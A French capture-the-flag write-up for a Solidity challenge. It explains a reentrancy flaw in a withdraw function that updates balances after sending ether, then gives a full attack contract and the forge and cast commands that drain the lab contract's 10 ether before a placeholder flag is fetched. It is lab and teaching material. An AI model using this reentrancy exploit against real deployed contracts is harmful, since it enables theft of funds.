# One at a time

> Votre ami vous présente son nouveau contrat, tout fier de lui. Montrez lui qu'il ferait mieux de retourner en cours.
> Connectez-vous à l'instance, récupérez votre wallet sur `/info`,
> exploitez le contrat puis demandez le flag sur `/flag`.

## Write-up

### Analyse du code

Après avoir analysé le code source, on remarque que lors de l'opération de retrait, la mise à jour des soldes est faite APRES l'envoi des fonds.

```solidity
function withdraw(uint256 amount) external {
    if (balances[msg.sender] >= amount) {
        (bool success, ) = msg.sender.call{value: amount}("");    // Envoi des ETH
        require(success);
        balances[msg.sender] -= amount;                           // Mise à jour du solde
    } else {
        revert("You do not have enough money");
    }
}
```

Or, comme vu dans le challenge `Wei king`, l'envoi des fonds sans données annexes déclenche la fonction receive() du contrat de destination. On peut alors imaginer un contrat malveillant qui fonctionne comme suit :

- Envoie un peu d'argent (ex: 1 ETH)
- Retire son argent (ici 1 ETH)
    - L'envoi déclenche immédiatement sa fonction receive() -> le solde n'est pas encore mis à jour dans le contrat
    - La fonction receive réitère le retrait.

On a donc une boucle récursive qui s'arrêtera lorsque le contrat n'aura plus d'argent.

## Exploitation

### Vérifications préliminaires:

On veut d'abord vérifier le total de l'argent détenu par le contrat.

```bash
$ cast balance $CONTRACT --rpc-url $RPC --ether
10.000000000000000000
```

On voit que le contrat contient 10 ether. On peut choisir de déposer un ether que l'on retirera en boucle. Écrivons l'exploit !

### Ecriture du contrat d'attaque

Voici un exemple de contrat pour exploiter la réentrance : 

```solidity
// SPDX-License-Identifier: MIT
pragma solidity >=0.6.12;

interface IChallenge {
    function settle() external payable;
    function withdraw(uint256 amount) external;
    function unlock() external;
}

contract Attack {
    IChallenge public target;
    uint256 public amount;

    function attack(address _target) external payable {
        target = IChallenge(_target);
        amount = msg.value;

        target.settle{value: msg.value}();   // 1. je me crédite d'un solde
        target.withdraw(msg.value);          // 2. premier retrait, déclenche receive()
        target.unlock();                     // 3. le contrat est vide
    }

    receive() external payable {
        uint256 bal = address(target).balance;
        if (bal > 0) {
            // Mon solde n'est pas encore décrémenté : le require passe à chaque réentrée
            target.withdraw(bal < amount ? bal : amount); // On évite le revert si le reste n'est pas un multiple de amount
        }
    }
}
```

On le déploie : 
```bash
$ forge create Attack.sol:Attack --rpc-url "$RPC" --private-key "$KEY" --broadcast

[⠊] Compiling...
[⠢] Compiling 1 files with Solc 0.8.24
[⠆] Solc 0.8.24 finished in 100.56ms
Compiler run successful!
Deployer: 0x1D4649fDDE40bFb2F5f63a0804Dd51Ef24710b87
Deployed to: 0x00454F7681B990082676f16e7d6135D8C3216310
Transaction hash: 0x4a79eaf9d45448473e8b51636b58bc005d71a9b260aaa237fb716b31a2d0ef7c
```

Notre contrat est bien déployé. On note son adresse de déploiement `ATTACK=0x00454F7681B990082676f16e7d6135D8C3216310`

Il ne nous reste plus qu'a lancer l'attaque :
```bash
$ cast send "$ATTACK" "attack(address)" "$CONTRACT" --value 1ether --private-key "$KEY" --rpc-url "$RPC" 

blockHash            0xffae5c6c048dd59dd4226dc2f415cc2f6dff252602af9035221fd2fe60e041cb
blockNumber          3
contractAddress      
cumulativeGasUsed    219149
effectiveGasPrice    1770801343
from                 0x1D4649fDDE40bFb2F5f63a0804Dd51Ef24710b87
gasUsed              219149
logs                 []
logsBloom            0x00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
root                 
status               1 (success)
transactionHash      0x9d5a02eb5ea12f84e7270ee589dd4d6815d89e2e3136ead92fb8353a7715b16e
transactionIndex     0
type                 2
blobGasPrice         1
blobGasUsed          
to                   0x00454F7681B990082676f16e7d6135D8C3216310
```
Notre attaque semble avoir fonctionné, vérifions :
```bash
$ cast balance $CONTRACT --rpc-url $RPC --ether
0.000000000000000000
```

Parfait, le contrat est bien vidé. on vérifie manuellement:
```bash
$ cast call $CONTRACT "isSolved()(bool)" --rpc-url $RPC
true

$ curl -s http://127.0.0.1:8000/flag
{"flag":"FLAG_HERE"}
```
